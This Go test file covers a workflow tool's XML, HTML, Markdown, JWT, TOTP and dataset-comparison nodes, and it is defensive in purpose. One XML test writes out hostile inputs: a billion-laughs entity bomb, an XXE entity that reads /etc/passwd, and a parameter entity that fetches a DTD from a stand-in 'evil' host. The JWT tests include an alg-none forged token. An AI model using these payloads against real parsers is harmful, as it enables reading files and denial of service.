package flows

import (
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base32"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"wemanageit/internal/modules/credentials"
)

// --- XML ---------------------------------------------------------------

const soapReply = `<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetHostsResponse>
      <host id="1" state="up">web-1</host>
      <host id="2">db-1</host>
      <total>2</total>
      <note>a &amp; b</note>
    </GetHostsResponse>
  </soap:Body>
</soap:Envelope>`

func TestXMLToJSON(t *testing.T) {
	out, err := runOne(t, "core.xml", map[string]any{"mode": "toJson"}, items(map[string]any{"data": soapReply, "keep": 1.0}))
	if err != nil {
		t.Fatal(err)
	}
	got := plainJSON(out[0][0].JSON)
	for _, want := range []string{`"soap:Envelope":{`, `"xmlns:soap":"http://schemas.xmlsoap.org/soap/envelope/"`,
		`"host":[{"$":{"id":"1","state":"up"},"_":"web-1"},{"$":{"id":"2"},"_":"db-1"}]`, `"total":"2"`, `"note":"a & b"`} {
		if !strings.Contains(got, want) {
			t.Errorf("%s lacks %s", got, want)
		}
	}
	if strings.Contains(got, `"keep"`) {
		t.Errorf("the item was not replaced: %s", got)
	}
	// Options: lists everywhere, merged attributes, no root, output field.
	out, err = runOne(t, "core.xml", map[string]any{"explicitArray": true, "mergeAttrs": true, "explicitRoot": false, "outputField": "parsed"},
		items(map[string]any{"data": `<r a="x"><b>1</b></r>`, "keep": 1.0}))
	if err != nil {
		t.Fatal(err)
	}
	if got := plainJSON(out[0][0].JSON["parsed"]); got != `{"a":"x","b":["1"]}` || out[0][0].JSON["keep"] != 1.0 {
		t.Errorf("options: %s", got)
	}
}

func TestXMLRefusesEntitiesAndBadInput(t *testing.T) {
	for name, doc := range map[string]string{
		"billion laughs": `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]><lolz>&lol2;</lolz>`,
		"xxe":            `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
		"parameter":      `<!DOCTYPE foo [<!ENTITY % p SYSTEM "http://evil/x.dtd"> %p;]><foo/>`,
	} {
		_, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": doc}))
		if err == nil || !strings.Contains(err.Error(), "refuses") {
			t.Errorf("%s: err = %v", name, err)
		}
	}
	for name, c := range map[string]struct{ doc, err string }{
		"undeclared entity": {`<a>&nope;</a>`, "not well formed"},
		"unclosed":          {`<a><b></a>`, "not well formed"},
		"two roots":         {`<a/><b/>`, "more than one root"},
		"empty":             {``, "no root element"},
		"charset":           {`<?xml version="1.0" encoding="EBCDIC"?><a/>`, "EBCDIC"},
		"deep":              {strings.Repeat("<a>", maxXMLDepth+1) + strings.Repeat("</a>", maxXMLDepth+1), "nested over"},
	} {
		_, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": c.doc}))
		if err == nil || !strings.Contains(err.Error(), c.err) {
			t.Errorf("%s: err = %v, want %q", name, err, c.err)
		}
	}
	// A plain DOCTYPE without a subset is fine, and Latin-1 reads.
	if _, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": `<!DOCTYPE note><note>x</note>`})); err != nil {
		t.Errorf("plain doctype: %v", err)
	}
	out, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><a>caf\xe9</a>"}))
	if err != nil || out[0][0].JSON["a"] != "café" {
		t.Errorf("latin-1: %v %v", out, err)
	}
	if _, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": 5.0})); err == nil || !strings.Contains(err.Error(), "not XML text") {
		t.Errorf("number: %v", err)
	}
}

func TestJSONToXML(t *testing.T) {
	in := items(map[string]any{"Envelope": map[string]any{"$": map[string]any{"version": "2"}, "Body": map[string]any{
		"host": []any{map[string]any{"$": map[string]any{"id": 1.0}, "_": "web <1>"}, "db"}, "empty": nil, "on": true}}})
	out, err := runOne(t, "core.xml", map[string]any{"mode": "toXml", "pretty": false}, in)
	if err != nil {
		t.Fatal(err)
	}
	want := `<?xml version="1.0" encoding="UTF-8"?>` + "\n" + `<Envelope version="2"><Body><empty></empty><host id="1">web &lt;1&gt;</host><host>db</host><on>true</on></Body></Envelope>`
	if got := out[0][0].JSON["data"]; got != want {
		t.Errorf("xml = %s", got)
	}
	// Round trip through the parser.
	back, err := parseXML(want, xmlOptions{attrKey: "$", charKey: "_", explicitRoot: true, trim: true})
	if err != nil || !strings.Contains(plainJSON(back), `"host":[{"$":{"id":"1"},"_":"web <1>"},"db"]`) {
		t.Errorf("round trip: %s %v", jsonString(back), err)
	}
	// Under a root element, headless, from one field.
	out, err = runOne(t, "core.xml", map[string]any{"mode": "toXml", "sourceField": "rows", "rootName": "list", "headless": true, "pretty": false, "xmlField": "x"},
		items(map[string]any{"rows": map[string]any{"a": 1.0, "b": "two"}}))
	if err != nil || out[0][0].JSON["x"] != `<list><a>1</a><b>two</b></list>` {
		t.Errorf("rooted: %v %v", out, err)
	}
	if _, err := runOne(t, "core.xml", map[string]any{"mode": "toXml"}, items(map[string]any{"bad name": 1.0, "ok": 2.0})); err == nil || !strings.Contains(err.Error(), "not an XML element name") {
		t.Errorf("bad name: %v", err)
	}
	if p := checkProblems("core.xml", map[string]any{"rootName": "1x", "attrKey": "_"}); !strings.Contains(p, "not an XML name") || !strings.Contains(p, "must differ") {
		t.Errorf("check: %q", p)
	}
}

// --- HTML --------------------------------------------------------------

const hostsPage = `<html><head><title>Hosts</title><style>p{}</style></head><body>
<h1>Hosts</h1>
<p class="lead">Two   hosts,
 <a href="/help">help</a>.</p>
<table class="hosts"><tr><th>Name</th><th>State</th></tr>
<tr><td><a href="/h/1">web-1</a></td><td class="up">up</td></tr>
<tr><td><a href="/h/2">db-1</a></td><td class="down">down</td></tr></table>
<form><input name="q" value="find me"><select name="s"><option value="a">A</option><option value="b" selected>B</option></select><textarea>notes</textarea></form>
<ul><li>one</li><li>two</li></ul>
<script>alert(1)</script>
</body></html>`

func TestHTMLExtract(t *testing.T) {
	rows := []any{
		map[string]any{"key": "title", "selector": "h1"},
		map[string]any{"key": "lead", "selector": "p.lead"},
		map[string]any{"key": "names", "selector": "table.hosts td:first-child a", "all": true},
		map[string]any{"key": "links", "selector": "table.hosts a", "return": "attribute", "attribute": "href", "all": true},
		map[string]any{"key": "firstRow", "selector": "table.hosts tr:nth-child(2)", "return": "html"},
		map[string]any{"key": "cell", "selector": "td.down", "return": "outerHtml"},
		map[string]any{"key": "q", "selector": "input[name=q]", "return": "value"},
		map[string]any{"key": "s", "selector": "select", "return": "value"},
		map[string]any{"key": "notes", "selector": "textarea", "return": "value"},
		map[string]any{"key": "missing", "selector": "nav"},
		map[string]any{"key": "nested.count", "selector": "td.up"},
	}
	out, err := runOne(t, "core.html", map[string]any{"extractions": rows}, items(map[string]any{"data": hostsPage, "other": 1.0}))
	if err != nil {
		t.Fatal(err)
	}
	j := out[0][0].JSON
	checks := map[string]any{"title": "Hosts", "lead": "Two hosts, help.", "q": "find me", "s": "b", "notes": "notes", "missing": nil,
		"cell": `<td class="down">down</td>`, "firstRow": `<td><a href="/h/1">web-1</a></td><td class="up">up</td>`}
	for k, want := range checks {
		if j[k] != want {
			t.Errorf("%s = %#v, want %#v", k, j[k], want)
		}
	}
	if jsonString(j["names"]) != `["web-1","db-1"]` || jsonString(j["links"]) != `["/h/1","/h/2"]` || jsonString(j["nested"]) != `{"count":"up"}` {
		t.Errorf("lists: %s", jsonString(j))
	}
	if _, kept := j["other"]; kept {
		t.Error("other fields were kept")
	}
	out, _ = runOne(t, "core.html", map[string]any{"extractions": rows[:1], "keepFields": true}, items(map[string]any{"data": hostsPage, "other": 1.0}))
	if out[0][0].JSON["other"] != 1.0 {
		t.Error("keepFields did not keep the item's fields")
	}
	if p := checkProblems("core.html", map[string]any{"extractions": []any{map[string]any{"key": "a", "selector": "td::"}, map[string]any{"key": "b", "selector": "a", "return": "attribute"}}}); !strings.Contains(p, "does not parse") || !strings.Contains(p, "name the attribute") {
		t.Errorf("check: %q", p)
	}
}

func TestHTMLToTextAndTable(t *testing.T) {
	got := mustRun(t, "core.html", map[string]any{"operation": "toText", "keepLinks": true}, items(map[string]any{"data": hostsPage}))
	var text string
	out, _ := runOne(t, "core.html", map[string]any{"operation": "toText", "keepLinks": true}, items(map[string]any{"data": hostsPage}))
	text = out[0][0].JSON["text"].(string)
	for _, want := range []string{"Hosts\n\nTwo hosts, help (/help).", "Name\tState", "web-1 (/h/1)\tup", "- one\n- two"} {
		if !strings.Contains(text, want) {
			t.Errorf("text %q lacks %q", text, want)
		}
	}
	if strings.Contains(text, "alert") || strings.Contains(text, "p{}") || strings.Contains(got, "<title>") {
		t.Errorf("scripts, styles or the head leaked: %q", text)
	}
	out, err := runOne(t, "core.html", map[string]any{"operation": "toTable", "tableFields": []any{"name", "state"}},
		items(map[string]any{"name": "web<1>", "state": "up"}, map[string]any{"name": "db", "state": nil}))
	if err != nil {
		t.Fatal(err)
	}
	if tbl := out[0][0].JSON["table"].(string); !strings.Contains(tbl, "<th>name</th><th>state</th>") || !strings.Contains(tbl, "<td>web&lt;1&gt;</td><td>up</td>") || len(out[0]) != 1 {
		t.Errorf("table = %s", tbl)
	}
}

// --- Markdown ----------------------------------------------------------

func TestMarkdownNode(t *testing.T) {
	md := "# Report\n\nAll **good**, see [docs](https://x.test/a).\n\n| Host | State |\n| --- | --- |\n| web | up |\n\n- [x] done\n\n<script>bad()</script>"
	out, err := runOne(t, "core.markdown", map[string]any{"text": "{{ $json.body }}", "outputField": "html"}, items(map[string]any{"body": md}))
	if err != nil {
		t.Fatal(err)
	}
	html := out[0][0].JSON["html"].(string)
	for _, want := range []string{"<h1>Report</h1>", "<strong>good</strong>", `<a href="https://x.test/a">docs</a>`, "<td>web</td>", `type="checkbox"`} {
		if !strings.Contains(html, want) {
			t.Errorf("html %q lacks %q", html, want)
		}
	}
	if strings.Contains(html, "<script>") {
		t.Errorf("raw HTML passed through: %s", html)
	}
	out, _ = runOne(t, "core.markdown", map[string]any{"text": "<b>x</b>\nline", "allowHtml": true, "hardBreaks": true}, items(map[string]any{}))
	if h := out[0][0].JSON["data"].(string); !strings.Contains(h, "<b>x</b><br>") {
		t.Errorf("allowHtml and hard breaks: %q", h)
	}
	// HTML back to Markdown.
	src := `<h2>Hosts</h2><p>Some <em>very</em> <strong>bold</strong> text_with_marks and <code>code</code>.</p>
<ul><li>one</li><li>two<ul><li>nested</li></ul></li></ul><ol><li>first</li><li>second</li></ol>
<blockquote><p>quoted</p></blockquote><pre><code class="language-go">x := 1
y := 2</code></pre><p><a href="https://x.test">link</a> <img src="i.png" alt="pic"></p>
<table><tr><th>A</th><th>B</th></tr><tr><td>1</td><td>2|3</td></tr></table><hr><script>no()</script>`
	out, err = runOne(t, "core.markdown", map[string]any{"mode": "toMarkdown"}, items(map[string]any{"data": src}))
	if err != nil {
		t.Fatal(err)
	}
	got := out[0][0].JSON["data"].(string)
	for _, want := range []string{"## Hosts", "Some _very_ **bold** text\\_with\\_marks and `code`.", "- one\n- two\n   - nested", "1. first\n2. second",
		"> quoted", "```go\nx := 1\ny := 2\n```", "[link](https://x.test) ![pic](i.png)", "| A | B |\n| --- | --- |\n| 1 | 2\\|3 |", "---"} {
		if !strings.Contains(got, want) {
			t.Errorf("markdown %q lacks %q", got, want)
		}
	}
	if strings.Contains(got, "no()") {
		t.Errorf("script leaked: %s", got)
	}
	// And Markdown it wrote turns back into the same structure.
	back, _ := markdownToHTML(got, false, false)
	for _, want := range []string{"<h2>Hosts</h2>", "<em>very</em>", "<blockquote>", "<table>"} {
		if !strings.Contains(back, want) {
			t.Errorf("round trip %q lacks %q", back, want)
		}
	}
	if _, err := runOne(t, "core.markdown", map[string]any{"text": "{{ $json.n }}"}, items(map[string]any{"n": 4.0})); err == nil {
		t.Error("a number was read as text")
	}
}

// --- JWT ---------------------------------------------------------------

func pemOf(t *testing.T, typ string, der []byte) string {
	return string(pem.EncodeToMemory(&pem.Block{Type: typ, Bytes: der}))
}

func jwtResources(values map[string]any) *fakeResources {
	return &fakeResources{res: map[string]credentials.Resource{"res": {ID: "res", Name: "Signing", Type: "jwt_key", Values: values}}}
}

func TestJWTSignVerifyDecode(t *testing.T) {
	rsaKey, _ := rsa.GenerateKey(rand.Reader, 2048)
	rsaDER, _ := x509.MarshalPKCS8PrivateKey(rsaKey)
	ecKey, _ := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	ecDER, _ := x509.MarshalECPrivateKey(ecKey)
	ecPub, _ := x509.MarshalPKIXPublicKey(&ecKey.PublicKey)
	_, edKey, _ := ed25519.GenerateKey(rand.Reader)
	edDER, _ := x509.MarshalPKCS8PrivateKey(edKey)
	secret := "an-hs256-secret-of-thirty-two-bytes!"
	for _, k := range []map[string]any{
		{"algorithm": "HS256", "secret": secret, "keyId": "k1"},
		{"algorithm": "HS512", "secret": secret + secret},
		{"algorithm": "RS256", "privateKey": pemOf(t, "PRIVATE KEY", rsaDER)},
		{"algorithm": "PS384", "privateKey": pemOf(t, "RSA PRIVATE KEY", x509.MarshalPKCS1PrivateKey(rsaKey))},
		{"algorithm": "ES256", "privateKey": pemOf(t, "EC PRIVATE KEY", ecDER), "publicKey": pemOf(t, "PUBLIC KEY", ecPub)},
		{"algorithm": "EdDSA", "privateKey": pemOf(t, "PRIVATE KEY", edDER)},
	} {
		alg := k["algorithm"].(string)
		f := jwtResources(k)
		out, r, err := runIntegration(t, f, "core.jwt", map[string]any{"claims": map[string]any{"role": "{{ $json.role }}"}, "issuer": "wmi", "audience": "api", "subject": "u1", "jwtId": true},
			"", Item{JSON: map[string]any{"role": "ops"}})
		if err != nil {
			t.Fatalf("%s sign: %v", alg, err)
		}
		tok := out[0][0].JSON["token"].(string)
		// The key never reaches the item, and the run hides it.
		if strings.Contains(jsonString(out), "PRIVATE") || strings.Contains(jsonString(out), secret) {
			t.Fatalf("%s: the key reached the item", alg)
		}
		if s, _ := k["secret"].(string); s != "" && !slices.Contains(r.store.secrets, s) {
			t.Errorf("%s: the secret is not hidden in the run", alg)
		}
		if p, _ := k["privateKey"].(string); p != "" && !slices.Contains(r.store.secrets, p) {
			t.Errorf("%s: the private key is not hidden in the run", alg)
		}
		out, _, err = runIntegration(t, f, "core.jwt", map[string]any{"operation": "verify", "token": "Bearer " + tok, "issuer": "wmi", "audience": "api", "includeHeader": true, "requireExpiry": true}, "", Item{JSON: map[string]any{}})
		if err != nil {
			t.Fatalf("%s verify: %v", alg, err)
		}
		j := out[0][0].JSON
		p := j["payload"].(map[string]any)
		if j["valid"] != true || p["role"] != "ops" || p["sub"] != "u1" || p["jti"] == nil || j["header"].(map[string]any)["alg"] != alg {
			t.Errorf("%s verified = %v", alg, j)
		}
		if k["keyId"] != nil && j["header"].(map[string]any)["kid"] != "k1" {
			t.Errorf("%s: kid = %v", alg, j["header"])
		}
		// Wrong audience or issuer fails.
		if _, _, err := runIntegration(t, f, "core.jwt", map[string]any{"operation": "verify", "token": tok, "audience": "other"}, "", Item{JSON: map[string]any{}}); err == nil {
			t.Errorf("%s: a token for another audience verified", alg)
		}
	}
}

func TestJWTRejects(t *testing.T) {
	secret := "an-hs256-secret-of-thirty-two-bytes!"
	key, _ := parseJWTKey("HS256", secret, "", "")
	now := time.Now()
	expired, _ := signJWT(key, map[string]any{"expiresIn": 60.0}, now.Add(-2*time.Hour))
	if _, _, err := verifyJWT(key, map[string]any{"token": expired}, now); err == nil || !strings.Contains(err.Error(), "expired") {
		t.Errorf("expired: %v", err)
	}
	if _, _, err := verifyJWT(key, map[string]any{"token": expired, "leeway": 3 * 3600.0}, now); err != nil {
		t.Errorf("leeway: %v", err)
	}
	noExp, _ := signJWT(key, map[string]any{"expiresIn": 0.0}, now)
	if _, _, err := verifyJWT(key, map[string]any{"token": noExp, "requireExpiry": true}, now); err == nil || !strings.Contains(err.Error(), "no expiry") {
		t.Errorf("require expiry: %v", err)
	}
	other, _ := parseJWTKey("HS256", strings.Repeat("x", 40), "", "")
	forged, _ := signJWT(other, map[string]any{}, now)
	if _, _, err := verifyJWT(key, map[string]any{"token": forged}, now); err == nil || !strings.Contains(err.Error(), "signature") {
		t.Errorf("forged: %v", err)
	}
	// alg confusion: an HS512 token is not accepted by an HS256 key.
	k512, _ := parseJWTKey("HS512", secret, "", "")
	t512, _ := signJWT(k512, map[string]any{}, now)
	if _, _, err := verifyJWT(key, map[string]any{"token": t512}, now); err == nil {
		t.Error("a token of another algorithm verified")
	}
	// alg none never parses.
	none := "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJ4In0."
	if _, _, err := verifyJWT(key, map[string]any{"token": none}, now); err == nil {
		t.Error("alg none verified")
	}
	if _, _, err := decodeJWT(none); err == nil {
		t.Error("alg none decoded")
	}
	// Decode needs no key and says it did not verify.
	out, err := runOne(t, "core.jwt", map[string]any{"operation": "decode", "token": forged, "includeHeader": true}, items(map[string]any{}))
	if err != nil || out[0][0].JSON["verified"] != false || out[0][0].JSON["header"].(map[string]any)["alg"] != "HS256" {
		t.Errorf("decode: %v %v", out, err)
	}
	// onInvalid output passes the item on.
	f := jwtResources(map[string]any{"algorithm": "HS256", "secret": secret})
	out, _, err = runIntegration(t, f, "core.jwt", map[string]any{"operation": "verify", "token": forged, "onInvalid": "output"}, "", Item{JSON: map[string]any{"n": 1.0}})
	if err != nil || out[0][0].JSON["valid"] != false || out[0][0].JSON["n"] != 1.0 {
		t.Errorf("onInvalid output: %v %v", out, err)
	}
	// Bad keys.
	for _, c := range []struct{ alg, secret, private, err string }{
		{"HS256", "short", "", "at least 32 bytes"},
		{"none", secret, "", "not a JWT algorithm"},
		{"RS256", "", "", "give a private key"},
		{"RS256", "", "not pem", "not PEM"},
	} {
		if _, err := parseJWTKey(c.alg, c.secret, c.private, ""); err == nil || !strings.Contains(err.Error(), c.err) {
			t.Errorf("%v: %v", c, err)
		}
	}
	ecKey, _ := ecdsa.GenerateKey(elliptic.P384(), rand.Reader)
	der, _ := x509.MarshalPKCS8PrivateKey(ecKey)
	if _, err := parseJWTKey("ES256", "", pemOf(t, "PRIVATE KEY", der), ""); err == nil || !strings.Contains(err.Error(), "not one for ES256") {
		t.Errorf("curve mismatch: %v", err)
	}
	// A verify-only key cannot sign; the wrong Credential type is refused.
	rsaKey, _ := rsa.GenerateKey(rand.Reader, 2048)
	pub, _ := x509.MarshalPKIXPublicKey(&rsaKey.PublicKey)
	vk, err := parseJWTKey("RS256", "", "", pemOf(t, "PUBLIC KEY", pub))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := signJWT(vk, map[string]any{}, now); err == nil {
		t.Error("a public key signed")
	}
	wrong := &fakeResources{res: map[string]credentials.Resource{"res": {ID: "res", Name: "Mail", Type: "smtp", Values: map[string]any{}}}}
	if _, _, err := runIntegration(t, wrong, "core.jwt", map[string]any{}, ""); err == nil || !strings.Contains(err.Error(), "jwt_key") {
		t.Errorf("wrong type: %v", err)
	}
	if p := checkProblems("core.jwt", map[string]any{"operation": "sign", "claims": "text", "expiresIn": -1.0}); !strings.Contains(p, "JWT Key Credential") || !strings.Contains(p, "JSON object") || !strings.Contains(p, "expires in") {
		t.Errorf("check: %q", p)
	}
}

// --- TOTP --------------------------------------------------------------

func TestTOTPNode(t *testing.T) {
	// RFC 6238's test secret and vectors.
	raw := "12345678901234567890"
	enc := base32.StdEncoding.EncodeToString([]byte(raw))
	k, err := parseTOTPKey(map[string]any{"secret": strings.ToLower(enc[:8]) + " " + enc[8:], "digits": 8.0})
	if err != nil {
		t.Fatal(err)
	}
	for at, want := range map[int64]string{59: "94287082", 1111111109: "07081804", 1234567890: "89005924", 2000000000: "69279037"} {
		if got := k.code(at / 30); got != want {
			t.Errorf("SHA1 at %d = %s, want %s", at, got, want)
		}
	}
	k256, _ := parseTOTPKey(map[string]any{"secret": base32.StdEncoding.EncodeToString([]byte(raw + "123456789012")), "digits": 8.0, "algorithm": "SHA256"})
	if got := k256.code(59 / 30); got != "46119246" {
		t.Errorf("SHA256 = %s", got)
	}
	f := &fakeResources{res: map[string]credentials.Resource{"res": {ID: "res", Name: "Switch", Type: "totp", Values: map[string]any{"secret": enc, "label": "admin@switch"}}}}
	out, r, err := runIntegration(t, f, "core.totp", map[string]any{}, "", Item{JSON: map[string]any{}})
	if err != nil {
		t.Fatal(err)
	}
	v := out[0][0].JSON["totp"].(map[string]any)
	code := v["code"].(string)
	if len(code) != 6 || v["label"] != "admin@switch" || v["secondsRemaining"].(int64) < 1 {
		t.Errorf("generate = %v", v)
	}
	if !slices.Contains(r.store.secrets, enc) || strings.Contains(jsonString(out), enc) {
		t.Error("the secret is not hidden")
	}
	out, _, err = runIntegration(t, f, "core.totp", map[string]any{"operation": "verify", "code": "{{ $json.c }}"}, "", Item{JSON: map[string]any{"c": code}}, Item{JSON: map[string]any{"c": "000000x"}})
	if err != nil || out[0][0].JSON["totp"].(map[string]any)["valid"] != true || out[0][1].JSON["totp"].(map[string]any)["valid"] != false {
		t.Errorf("verify = %v %v", out, err)
	}
	if _, err := parseTOTPKey(map[string]any{"secret": "not base32 !"}); err == nil {
		t.Error("a bad secret parsed")
	}
	if p := checkProblems("core.totp", map[string]any{"window": 9.0}); !strings.Contains(p, "TOTP Secret") || !strings.Contains(p, "0 to 5") {
		t.Errorf("check: %q", p)
	}
}

// --- Compare Datasets --------------------------------------------------

func TestCompareDatasets(t *testing.T) {
	a := items(map[string]any{"id": 1.0, "name": "web", "ip": "10.0.0.1", "seen": "mon"},
		map[string]any{"id": 2.0, "name": "db", "ip": "10.0.0.2", "seen": "mon"},
		map[string]any{"id": 3.0, "name": "old"},
		map[string]any{"name": "no id"})
	b := items(map[string]any{"uuid": 1.0, "id": 1.0, "name": "web", "ip": "10.0.0.1", "seen": "tue"},
		map[string]any{"uuid": "2", "id": 2.0, "name": "db", "ip": "10.0.0.9"},
		map[string]any{"uuid": 4.0, "id": 4.0, "name": "new"})
	params := map[string]any{"fields": []any{map[string]any{"fieldA": "id", "fieldB": "uuid"}}, "skipFields": []any{"seen", "uuid"}, "looseTypes": true}
	out, err := runOne(t, "core.compare", params, a, b)
	if err != nil {
		t.Fatal(err)
	}
	names := func(h int) string {
		var s []string
		for _, it := range out[h] {
			s = append(s, fmt.Sprint(it.JSON["name"]))
		}
		return strings.Join(s, ",")
	}
	if names(0) != "old,no id" || names(1) != "web" || names(3) != "new" || len(out[2]) != 1 {
		t.Fatalf("outputs: inA %s, same %s, different %d, inB %s", names(0), names(1), len(out[2]), names(3))
	}
	d := out[2][0].JSON
	if jsonString(d["different"]) != `{"ip":{"inputA":"10.0.0.2","inputB":"10.0.0.9"}}` || d["same"].(map[string]any)["name"] != "db" || d["keys"].(map[string]any)["uuid"] != 2.0 {
		t.Errorf("different = %s", jsonString(d))
	}
	if p := out[2][0].PairedItem; len(p) != 2 || p[1].Input != 1 || p[1].Item != 1 {
		t.Errorf("pairs = %v", p)
	}
	// Strict types: "2" is not 2.
	params["looseTypes"] = false
	out, _ = runOne(t, "core.compare", params, a, b)
	if len(out[0]) != 3 || len(out[3]) != 2 {
		t.Errorf("strict: %v", out)
	}
	for resolve, want := range map[string]string{"a": "10.0.0.2", "b": "10.0.0.9", "mix": "10.0.0.9"} {
		out, _ := runOne(t, "core.compare", map[string]any{"fields": []any{map[string]any{"fieldA": "id", "fieldB": "id"}}, "onlyFields": []any{"ip"}, "resolve": resolve}, a, b)
		if len(out[2]) != 1 || out[2][0].JSON["ip"] != want {
			t.Errorf("%s: %v", resolve, jsonString(jsonOf(out[2])))
		}
		if resolve == "mix" && out[2][0].JSON["seen"] != "mon" {
			t.Errorf("mix lost A's fields: %v", out[2][0].JSON)
		}
	}
	if in, outs := (compareNode{}).Ports(nil); len(in) != 2 || strings.Join(outs, ",") != "inA,same,different,inB" {
		t.Errorf("ports = %v %v", in, outs)
	}
	if p := checkProblems("core.compare", map[string]any{"fields": []any{}}); !strings.Contains(p, "match on") {
		t.Errorf("check: %q", p)
	}
}

func TestCompareDatasetsInAGraph(t *testing.T) {
	g := &Graph{Nodes: []Node{
		{ID: "start", Name: "Start", Type: "trigger.manual"},
		{ID: "a", Name: "A", Type: "core.splitOut", Parameters: map[string]any{"field": "a"}},
		{ID: "b", Name: "B", Type: "core.splitOut", Parameters: map[string]any{"field": "b"}},
		{ID: "cmp", Name: "Compare", Type: "core.compare", Parameters: map[string]any{"fields": []any{map[string]any{"fieldA": "k", "fieldB": "k"}}}},
	}, Edges: []Edge{{ID: "1", Source: "start", Target: "a"}, {ID: "2", Source: "start", Target: "b"},
		{ID: "3", Source: "a", Target: "cmp", TargetHandle: "in0"}, {ID: "4", Source: "b", Target: "cmp", TargetHandle: "in1"}}}
	r, err := runGraph(t, g, map[string]any{"a": []any{map[string]any{"k": 1.0}, map[string]any{"k": 2.0}}, "b": []any{map[string]any{"k": 2.0}, map[string]any{"k": 3.0}}})
	if err != nil {
		t.Fatal(err)
	}
	if outputOf(r, "cmp", 0) != `[{"k":1}]` || outputOf(r, "cmp", 1) != `[{"k":2}]` || outputOf(r, "cmp", 3) != `[{"k":3}]` {
		t.Errorf("outputs: %s %s %s %s", outputOf(r, "cmp", 0), outputOf(r, "cmp", 1), outputOf(r, "cmp", 2), outputOf(r, "cmp", 3))
	}
}

// The new nodes keep the engine's item limits: a node's output over 1 MiB
// an item fails.
func TestTextNodesItemLimit(t *testing.T) {
	big := "<r>" + strings.Repeat("<x>abcdefgh</x>", 120_000) + "</r>"
	out, err := runOne(t, "core.xml", map[string]any{}, items(map[string]any{"data": big}))
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := normalizeItems(out, [][]Item{items(map[string]any{})}); err == nil || !strings.Contains(err.Error(), "at most 1 MiB") {
		t.Errorf("a 1 MiB+ item passed: %v", err)
	}
	_ = context.Background
}

// plainJSON is JSON without HTML escaping, for readable assertions.
func plainJSON(v any) string {
	var b bytes.Buffer
	e := json.NewEncoder(&b)
	e.SetEscapeHTML(false)
	_ = e.Encode(v)
	return strings.TrimSpace(b.String())
}
